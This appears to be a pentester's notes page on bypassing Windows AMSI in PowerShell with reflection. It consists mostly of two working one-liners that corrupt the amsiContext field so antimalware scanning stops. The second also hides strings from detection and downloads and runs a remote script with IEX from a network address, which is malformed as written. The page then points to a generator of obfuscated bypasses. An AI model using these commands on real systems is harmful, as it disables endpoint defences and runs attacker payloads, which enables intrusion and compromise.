# ByPass AMSI with Reflection in PS

* PowerShell stores information about AMSI in _<mark style="color:red;">**System.Management.Automation.AmsiUtils**</mark>_ class
* _<mark style="color:red;">**GetType**</mark>_ is the key element of reflection&#x20;
  * Invoke through _<mark style="color:red;">**System.Management.Automation.PSReference**</mark>_, or _<mark style="color:red;">**\[Ref]**</mark>_
* _<mark style="color:red;">**GetFields**</mark>_ to enumate all objects and variables contained in the returned result from _<mark style="color:red;">**GetType**</mark>_

```powershell
$a=[Ref].Assembly.GetTypes();Foreach($b in $a) {if ($b.Name -like "*iUtils") {$c=$b}};$d=$c.GetFields('NonPublic,Static');Foreach($e in $d) {if ($e.Name -like "*Context") {$f=$e}};$g=$f.GetValue($null);[IntPtr]$ptr=$g;[Int32[]]$buf = @(0);[System.Runtime.InteropServices.Marshal]::Copy($buf, 0, $ptr, 1)
```

<figure><img src="../../../.gitbook/assets/Screenshot 2024-08-02 at 6.34.32 PM.png" alt=""><figcaption></figcaption></figure>

Another way from Internet

```powershell
powershell "$x=[Ref].Assembly.GetType('System.Management.Automation.Am'+'siUt'+'ils');$y=$x.GetField('am'+'siCon'+'text',[Reflection.BindingFlags]'NonPublic,Static');$z=$y.GetValue($null);[Runtime.InteropServices.Marshal]::WriteInt32($z,0x41424344);IEX (new-object system.net.webclient).downloadstring('http://192.168.0.74.1/sc.txt')"
```

Both ways above will be flagged by AMSI. Try the following websiet

* [https://amsi.fail/](https://amsi.fail/)
